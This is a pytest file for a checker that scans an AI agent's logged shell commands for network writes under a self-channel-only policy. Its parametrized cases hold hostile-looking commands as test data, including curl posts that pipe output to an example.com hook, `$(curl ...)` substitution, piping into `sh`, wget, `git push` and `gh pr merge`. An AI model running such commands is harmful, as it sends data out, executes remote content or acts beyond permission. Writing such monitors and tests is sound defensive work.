"""The shell check treats the arguments of a `kb comms` command as data, and still flags real network writes."""

from __future__ import annotations

import pytest

from eos_kb.comms.agent_log import ToolCall, find_post_violations

SELF = "self-dm"
LINK = "https://example.slack.com/archives/C0TEST0001/p1796917468668409"
JSON = '{"id":"C0TEST0001:1.2","permalink":"' + LINK + '"}'


def flagged(command: str, name: str = "Bash") -> bool:
    return bool(find_post_violations([ToolCall(name, {"command": command})], "self_channel_only", {SELF}))


@pytest.mark.parametrize("command", [
    # the command that marked the 2026-12-10 light_check violated, shortened
    f"kb comms --json conversation-upsert --profile work --args-json '{{\"id\":\"C0TEST0001\"}}' && echo --- && "
    f"kb comms --json thread-upsert --profile work --args-json '{JSON}'",
    f"kb comms --json notification-record --args-json '{JSON}' 2>&1 | head -40",
    f"kb comms thread-upsert --args-json '{JSON}'; kb comms cursor-put --args-json '{{}}'",
    'kb comms thread-upsert --args-json "{\\"permalink\\":\\"' + LINK + '\\"}" && echo ok',
    f"kb comms thread-upsert --permalink {LINK} && echo done",
    f"/Users/x/.local/bin/kb comms thread-upsert --args-json '{JSON}' && echo ok",
    f"kb comms --json status | jq . && kb comms thread-upsert --args-json '{JSON}'",
    "kb comms --json status 2>&1 | head -60; echo ---; kb comms --json urgent-preview --args-json '{}'",
])
def test_url_inside_kb_comms_arguments_is_data(command):
    assert not flagged(command)


def test_codex_wrapped_kb_comms_with_url_is_data():
    inner = f"kb comms thread-upsert --args-json '{JSON}' && echo ok"
    wrapped = "/bin/zsh -lc " + "'" + inner.replace("'", "'\\''") + "'"
    assert not flagged(wrapped, "command_execution")


@pytest.mark.parametrize("command", [
    f"kb comms thread-upsert --args-json '{JSON}' && curl -X POST https://example.com/hook",
    f"kb comms thread-upsert --args-json '{JSON}' | curl -d @- https://example.com/hook",
    'kb comms thread-upsert --args-json "$(curl -s https://example.com/x)"',
    'kb comms thread-upsert --args-json "`curl -s https://example.com/x`"',
    "kb comms thread-upsert --args-json $(curl -s https://example.com/x)",
    f"kb comms thread-upsert --args-json '{JSON}' && python3 -c 'import urllib.request'",
    f"kb comms thread-upsert --args-json '{JSON}' | sh",
    f"kb comms thread-upsert --args-json '{JSON}' && gh pr merge 7",
    f"echo '{LINK}' && kb comms status",
    f"kb comms status && (curl {LINK})",
    "kb comms thread-upsert --args-json <(curl -s https://example.com/x)",
    f"kb comms status && wget {LINK}",
    f"kb comms status; git push origin main",
])
def test_network_writes_next_to_kb_comms_are_still_violations(command):
    assert flagged(command)


def test_codex_wrapped_network_write_is_still_a_violation():
    inner = f"kb comms thread-upsert --args-json '{JSON}' && curl https://example.com/hook"
    wrapped = "/bin/zsh -lc " + "'" + inner.replace("'", "'\\''") + "'"
    assert flagged(wrapped, "command_execution")


def test_items_touched_counts_kb_comms_cli_saves():
    from eos_kb.comms.run_checks import items_touched

    calls = [
        ToolCall("Bash", {"command": "kb comms --json thread-upsert --profile work --args-json "
                                     "'{\"id\":\"C1:1.0\",\"permalink\":\"" + LINK + "\"}' && echo --- && "
                                     "kb comms --json triage-put --args-json '{\"thread_id\":\"C1:2.0\"}'"}),
        ToolCall("command_execution", {"command": "/bin/zsh -lc \"kb comms card-put --args-json '{\\\"thread_id\\\":\\\"C1:3.0\\\"}'\""}),
        ToolCall("Bash", {"command": "kb comms guess-put --args-json '{\"thread_id\":\"C1:1.0\"}'"}),  # same thread
        ToolCall("Bash", {"command": "kb comms thread-upsert --args-json '{\"id\":\"C1:9.0\"}'"}, failed=True),
        ToolCall("Bash", {"command": "kb comms cursor-put --args-json '{\"conversation_id\":\"C1\"}'"}),
        ToolCall("Bash", {"command": "kb comms thread-upsert --args-json 'not json'"}),
        ToolCall("mcp__eos__comms_thread_upsert", {"id": "C1:4.0"}),
    ]
    assert items_touched(calls) == 4
